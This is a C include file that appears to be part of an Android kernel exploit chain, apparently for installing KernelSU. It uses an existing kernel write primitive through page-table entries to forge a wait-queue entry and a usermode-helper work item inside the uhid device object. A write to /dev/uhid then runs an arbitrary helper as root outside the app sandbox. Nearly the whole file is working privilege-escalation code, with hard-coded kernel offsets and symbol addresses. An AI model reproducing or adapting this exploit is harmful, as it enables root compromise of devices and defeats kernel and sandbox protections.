/* ksu_umh.inc — kernel-domain UMH trigger via uhid report_wait hijack.
 *
 * Reuses the CVE-2026-143204 umh-61821 layout (verified on this 6.18.21
 * kernel): a fake wait_queue_entry whose func is aio_poll_wake, whose
 * container (poll_iocb) has work_scheduled=0 and a work_struct at +0x40
 * carrying func=call_usermodehelper_exec_work and the subprocess_info
 * fields (complete/path/argv/envp) at the work_struct base.  Waking the
 * wait queue (uhid_report_wake_up -> wake_up_interruptible) calls
 * aio_poll_wake(mask=0) -> schedule_work(&req->work) -> kworker ->
 * call_usermodehelper_exec_work -> user_mode_thread runs the helper with
 * root/init creds (kernel domain, no app seccomp).
 *
 * The fake objects live in the unused slack of the uhid kmalloc-16k object
 * (struct uhid_device is 0x2410 bytes; obj is 16 KiB aligned): pages 1/2
 * of the object are mapped via spare self-map PTE slots 45/46, the trigger
 * is a UHID_GET_REPORT_REPLY write to /dev/uhid after setting
 * running/report_running/report_id/report_type and pointing
 * report_wait.head at the fake entry.  Everything is restored afterwards.
 *
 * Requires from the including tool: logmsg(), kg_dsb_ish(), kg_isb(),
 * region, pte (self-map PTE page view), g_uhid_fd, PTE_FLAGS_N.
 */
#ifndef KSU_UMH_INC
#define KSU_UMH_INC
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>

#define UMH_OFF_RUNNING      0x28ULL
#define UMH_OFF_REPORT_WAIT  0x12b0ULL
/* report_running/report_id/report_type live at obj+0x12c8..0x12d4 (page 1
 * offset 0x2c8..); use page-relative offsets with pg1. */
#define UMH_P1_REPORT_RUN    0x2c8
#define UMH_P1_REPORT_ID     0x2cc
#define UMH_P1_REPORT_TYPE   0x2d0
#define UMH_EV_GET_REPORT_REPLY 10U
#define UMH_LINK_AIO_POLL_WAKE 0xffffffc08079f998ULL
#define UMH_LINK_UMH_EXEC_WORK 0xffffffc0804deb24ULL
#define UMH_FAKE_BASE        0x2500ULL   /* slack after struct uhid_device (0x2410) */
#define UMH_SLOT_PG1         45
#define UMH_SLOT_PG2         46

static void umh_put64(uint8_t *p, size_t off, uint64_t v) { memcpy(p + off, &v, 8); }
static void umh_put32(uint8_t *p, size_t off, uint32_t v) { memcpy(p + off, &v, 4); }

static inline void umh_dsb(void) { __asm__ __volatile__("dsb ish" ::: "memory"); }
static inline void umh_isb(void) { __asm__ __volatile__("isb" ::: "memory"); }

static int ksu_umh_trigger(volatile uint64_t *pte, uint8_t *region, uint64_t obj,
                           uint64_t slide, uint64_t pte_flags,
                           const char *helper_path, const char *marker_path,
                           const char *done_marker, int wait_ms, const char *tag) {
    if ((obj >> 48) != 0xffff || (obj & 0x3fffULL) != 0) {
        logmsg("UMH[%s] bad uhid obj=0x%llx (expect direct-map 16k aligned)",
               tag ? tag : "?", (unsigned long long)obj);
        return -1;
    }
    if (strlen(helper_path) + 1 > 0x60 || strlen(marker_path) + 1 > 0x40) {
        logmsg("UMH[%s] helper/marker path too long", tag ? tag : "?");
        return -1;
    }
    uint64_t pa_uhid = (obj & ~0xfffULL) - 0xffffff8000000000ULL;
    uint64_t base_va = obj + UMH_FAKE_BASE;
    uint64_t head_va = obj + UMH_OFF_REPORT_WAIT + 8ULL; /* wait_queue_head.head */
    /* Map uhid pages 1 and 2 via fresh slots far from accessed VAs (0/1/17/44/300
     * and the gate's 100..250 candidates); zero-first + DSB/ISB + logmsg barrier
     * before the real PTE to avoid stale TLB (same pattern as the gate). */
    static const int pairs[4][2] = { {70, 80}, {90, 110}, {130, 150}, {270, 290} };
    uint8_t *pg0 = region + 44 * 0x1000;   /* PTE[44] = PA_uhid (payload) */
    uint8_t *pg1 = NULL, *pg2 = NULL;
    int slot1 = -1, slot2 = -1;
    for (int ci = 0; ci < 4 && !pg1; ci++) {
        int s1 = pairs[ci][0], s2 = pairs[ci][1];
        pte[s1] = 0; pte[s2] = 0;
        umh_dsb(); umh_isb();
        logmsg("UMH[%s] map uhid pg1/2: PTE[%d]=PA(0x%llx) PTE[%d]=PA(0x%llx) (obj=0x%llx base=0x%llx)",
               tag ? tag : "?", s1, (unsigned long long)(pa_uhid + 0x1000),
               s2, (unsigned long long)(pa_uhid + 0x2000),
               (unsigned long long)obj, (unsigned long long)base_va);
        pte[s1] = (pa_uhid + 0x1000) | pte_flags;
        pte[s2] = (pa_uhid + 0x2000) | pte_flags;
        umh_dsb(); umh_isb();
        logmsg("UMH[%s] pte readback k[%d]=0x%llx s[%d]=0x%llx",
               tag ? tag : "?", s1, (unsigned long long)pte[s1], s2, (unsigned long long)pte[s2]);
        uint8_t *t1 = region + (size_t)s1 * 0x1000;
        uint8_t *t2 = region + (size_t)s2 * 0x1000;
        uint64_t hn = 0, hp = 0;
        memcpy(&hn, t1 + 0x2b8, 8); memcpy(&hp, t1 + 0x2c0, 8);
        logmsg("UMH[%s] uhid report_wait.head=0x%llx/0x%llx (expect 0x%llx) running=%u",
               tag ? tag : "?", (unsigned long long)hn, (unsigned long long)hp,
               (unsigned long long)head_va, (unsigned)pg0[UMH_OFF_RUNNING]);
        if (hn == head_va && hp == head_va) { pg1 = t1; pg2 = t2; slot1 = s1; slot2 = s2; }
        else { pte[s1] = 0; pte[s2] = 0; umh_dsb(); umh_isb(); }
    }
    if (!pg1) {
        logmsg("UMH[%s] report_wait head unexpected on all candidate slots -> abort (no trigger)", tag ? tag : "?");
        return -1;
    }
    /* zero slack 0x2410..0x2a00 (page2 offsets 0x410..0xa00) and build fakes */
    memset(pg2 + 0x410, 0, 0xa00 - 0x410);
    uint8_t *b = pg2 + (UMH_FAKE_BASE - 0x2000ULL); /* obj+0x2500 */
    /* wait_queue_entry at base: flags=0, private=0, func=aio_poll_wake, entry */
    umh_put64(b, 0x10, UMH_LINK_AIO_POLL_WAKE + slide);
    umh_put64(b, 0x18, head_va);
    umh_put64(b, 0x20, head_va);
    /* poll_iocb base = wait - 0x18: work_scheduled@+0x15 = base-3 (0), work@+0x40 = base+0x28 */
    /* work_struct / subprocess_info at base+0x28 */
    umh_put64(b, 0x30, base_va + 0x30);       /* work.entry.next = &work.entry */
    umh_put64(b, 0x38, base_va + 0x30);       /* work.entry.prev = &work.entry */
    umh_put64(b, 0x40, UMH_LINK_UMH_EXEC_WORK + slide); /* work.func */
    umh_put64(b, 0x48, base_va + 0x100);      /* sub.complete */
    umh_put64(b, 0x50, base_va + 0x180);      /* sub.path */
    umh_put64(b, 0x58, base_va + 0x200);      /* sub.argv */
    umh_put64(b, 0x60, base_va + 0x220);      /* sub.envp */
    umh_put32(b, 0x68, 0);                    /* sub.wait = UMH_NO_WAIT */
    /* completion at base+0x100: done=0, lock=0, task_list self-loop @+0x10 */
    umh_put64(b, 0x110, base_va + 0x110);
    umh_put64(b, 0x118, base_va + 0x110);
    /* strings */
    strcpy((char *)b + 0x180, helper_path);
    strcpy((char *)b + 0x260, "PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/data/adb/ksu/bin");
    strcpy((char *)b + 0x2e0, "KSU_PACKAGE=me.yuki.fina");
    strcpy((char *)b + 0x340, marker_path);
    /* argv = {path, marker, NULL}; envp = {env1, env2, NULL} */
    umh_put64(b, 0x200, base_va + 0x180);
    umh_put64(b, 0x208, base_va + 0x340);
    umh_put64(b, 0x210, 0);
    umh_put64(b, 0x220, base_va + 0x260);
    umh_put64(b, 0x228, base_va + 0x2e0);
    umh_put64(b, 0x230, 0);
    /* uhid report_wait.head -> fake entry; report_* fields for the trigger */
    umh_put64(pg1, 0x2b8, base_va + 0x18);
    umh_put64(pg1, 0x2c0, base_va + 0x18);
    pg1[UMH_P1_REPORT_RUN] = 1;
    umh_put32(pg1, UMH_P1_REPORT_ID, 1);
    umh_put32(pg1, UMH_P1_REPORT_TYPE, UMH_EV_GET_REPORT_REPLY);
    pg0[UMH_OFF_RUNNING] = 1;
    umh_dsb(); umh_isb();
    (void)unlink(marker_path);
    logmsg("UMH[%s] trigger: write UHID_GET_REPORT_REPLY id=1 to /dev/uhid (fd=%d)",
           tag ? tag : "?", g_uhid_fd);
    uint32_t ev8[2] = { UMH_EV_GET_REPORT_REPLY, 1U };
    errno = 0;
    ssize_t wn = write(g_uhid_fd, ev8, sizeof(ev8));
    logmsg("UMH[%s] trigger write rc=%zd errno=%d", tag ? tag : "?", wn, errno);
    {
        uint64_t wd = 0, wf = 0, sc = 0; uint8_t rr = 0, rn = 0;
        memcpy(&wd, b + 0x28, 8);            /* work.data */
        memcpy(&wf, b + 0x40, 8);            /* work.func */
        memcpy(&sc, b + 0x48, 8);            /* sub_info.complete (xchg->NULL on umh_complete) */
        rr = pg1[UMH_P1_REPORT_RUN];
        rn = pg0[UMH_OFF_RUNNING];
        logmsg("UMH[%s] diag after trigger: report_running=%u running=%u work_data=0x%llx work_func=0x%llx sub_complete=0x%llx",
               tag ? tag : "?", (unsigned)rr, (unsigned)rn,
               (unsigned long long)wd, (unsigned long long)wf, (unsigned long long)sc);
    }
    int seen = 0;
    if (wn == (ssize_t)sizeof(ev8)) {
        /* Wait for the helper's completion marker (e.g. KSU_HELPER_DONE) so the
         * permissive window stays open while it runs; a NULL done_marker only
         * waits for the file to appear. */
        for (int i = 0; i < wait_ms / 10; i++) {
            if (access(marker_path, R_OK) == 0) {
                if (!done_marker) { seen = 1; break; }
                static char tb[16384];
                int tf = open(marker_path, O_RDONLY);
                if (tf >= 0) {
                    ssize_t tn = read(tf, tb, sizeof(tb) - 1);
                    close(tf);
                    if (tn > 0) {
                        tb[tn] = 0;
                        int ok = 1;
                        for (ssize_t k = 0; k < tn; k++) if (tb[k] == 0) tb[k] = ' ';
                        if (strstr(tb, done_marker)) ok = 1; else ok = 0;
                        if (ok) { seen = 1; break; }
                    }
                }
            }
            usleep(10000);
        }
    }
    if (seen) {
        static char mb[4096];
        int mf = open(marker_path, O_RDONLY);
        if (mf >= 0) {
            ssize_t mn = read(mf, mb, sizeof(mb) - 1);
            close(mf);
            if (mn > 0) {
                mb[mn] = 0;
                for (ssize_t k = 0; k < mn; k++) if (mb[k] == '\n' || mb[k] == 0) mb[k] = ' ';
                logmsg("UMH[%s] marker: %.600s", tag ? tag : "?", mb);
            }
        }
    } else {
        logmsg("UMH[%s] marker done='%s' not seen within %dms", tag ? tag : "?",
               done_marker ? done_marker : "(file)", wait_ms);
    }
    /* restore uhid fields and unmap spare slots */
    umh_put64(pg1, 0x2b8, head_va);
    umh_put64(pg1, 0x2c0, head_va);
    pg1[UMH_P1_REPORT_RUN] = 0;
    umh_put32(pg1, UMH_P1_REPORT_ID, 0);
    umh_put32(pg1, UMH_P1_REPORT_TYPE, 0);
    pg0[UMH_OFF_RUNNING] = 0;
    umh_dsb(); umh_isb();
    pte[slot1] = 0; pte[slot2] = 0;
    umh_dsb(); umh_isb();
    logmsg("UMH[%s] restored (seen=%d slots=%d/%d)", tag ? tag : "?", seen, slot1, slot2);
    return seen ? 0 : -1;
}
#endif
